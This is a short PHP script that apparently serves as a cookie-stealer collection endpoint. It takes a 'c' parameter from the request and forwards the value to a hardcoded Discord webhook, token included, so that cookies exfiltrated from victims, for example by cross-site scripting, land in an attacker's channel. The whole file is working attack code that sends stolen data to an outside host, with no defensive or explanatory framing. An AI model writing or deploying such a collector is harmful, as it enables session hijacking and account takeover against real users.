<?php
header('Content-Type: text/plain');
$cookie = $_GET['c'] ?? $_POST['c'] ?? '';
if ($cookie === '') exit;

// decodifica para json
$payload = json_encode(['content' => "```$cookie```"]);
file_get_contents(
  'https://discord.com/api/webhooks/1473759973040197920/vT94Qbkbu91fYbvDrOt5ldLDu_un-ZlonYAmUiKc8vUAYQx72EPNj_DzrShZz3nS2aUX',
  false,
  stream_context_create(['http' => [
    'method'  => 'POST',
    'header'  => 'Content-Type: application/json',
    'content' => $payload
  ]])
);
echo 'ok';
